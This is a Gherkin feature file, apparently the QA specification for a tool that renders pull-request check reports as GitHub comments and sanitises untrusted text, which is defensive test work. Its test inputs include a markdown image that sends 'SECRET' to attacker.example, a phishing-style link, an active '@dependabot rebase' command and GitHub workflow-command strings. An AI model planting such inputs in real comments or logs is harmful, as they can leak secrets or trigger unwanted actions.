# Issue #8: the report that the comment will show, and the untrusted text in it.
#
# Scenarios tagged @test run under "vp test", in the file the tag's comment names.
# This repository has no Cucumber runner; these scenarios are the QA guide.

Feature: Render a report in which untrusted text can do nothing

  # tests/comment.test.ts
  @test
  Scenario: A pull request with failed checks
    Given the recorded checks and logs of #1457
    When the report is rendered
    Then it leads with the failure
    And a fenced block quotes the ERR_PNPM_MINIMUM_RELEASE_AGE_VIOLATION and postcss@8.5.31 lines
    And it says that postcss@8.5.31 is a lockfile change that the pull request does not name
    And its last line is "Merge readiness: not ready — 7 checks failed"

  @test
  Scenario: The logs cannot be read
    Given the unreadable-logs case, where GitHub answers 404 for each log
    When the report is rendered
    Then the failed checks are named and linked, and no cause is stated

  @test
  Scenario: Every check passed and nothing needs a closer look
    Given the passing-checks case
    When the report is rendered
    Then it is the brief form, without section headings
    And its last line starts with "Merge readiness: ready"

  @test
  Scenario Outline: The readiness lines match the graders of the dependency-review plugin
    When the <pattern> pattern is applied to the readiness lines of the four recorded cases
    Then it matches only <cases>

    Examples:
      | pattern         | cases                         |
      | merge-ready     | passing-checks                |
      | merge-unknown   | pending-checks and no-checks  |
      | merge-not-ready | failing-checks                |

  @test
  Scenario: The footer
    When any report is rendered
    Then it says that the review is advisory
    And it says that text injected into release notes can make a breaking item look routine

  # tests/report.test.ts
  @test
  Scenario: Content longer than a comment can hold
    Given sections with more than 65,000 characters
    When the report is rendered
    Then the longest lists are shortened and end with "and N more"
    And no fenced block is cut open, and the readiness line is still the last line

  # tests/text.test.ts
  @test
  Scenario: An image in untrusted text
    Given the text "![x](https://attacker.example/?d=SECRET)"
    When it is made safe
    Then nothing of the image or its URL remains

  @test
  Scenario: A link in untrusted text
    Given the text "[click](https://attacker.example/login)"
    When it is made safe
    Then only the plain word "click" remains

  @test
  Scenario: References to other repositories
    Given the text "https://github.com/vuejs/core/issues/123" and "vuejs/core#123"
    When it is made safe
    Then both are in code spans, where GitHub creates no link and no backlink

  @test
  Scenario: Mentions, commands, HTML, and fences
    Given a text with "@someone", "@dependabot rebase", "#12", an HTML tag, and three backticks
    When it is shown in prose and in a fenced log block
    Then no mention or command is active, no HTML is rendered, and the fence stays closed

  @manual
  Scenario: GitHub's own renderer agrees
    Given the hostile texts of tests/text.test.ts after they are made safe
    When they are sent to POST /markdown
    Then the answer has only paragraphs, lists, and code

  # tests/log-excerpt.test.ts
  @test
  Scenario: The lines that say what failed
    Given a job log in which one step failed
    When the excerpt is taken
    Then it has the error lines of that step, without timestamps and colors
    And it has at most 20 lines, with the left-out lines counted

  # tests/http.test.ts
  @test
  Scenario: A log is on another host
    Given GitHub redirects a log request to productionresultssa0.blob.core.windows.net
    When the log is read
    Then the second request has no Authorization header

  @test
  Scenario: A log redirect to any other host
    When the log is read
    Then the second request is not sent

  # tests/review.test.ts
  @test
  Scenario: Text that looks like a workflow command
    Given a log line "::error::boom" and a check with the name "::add-mask::abc"
    When the review runs
    Then neither text is written to stdout
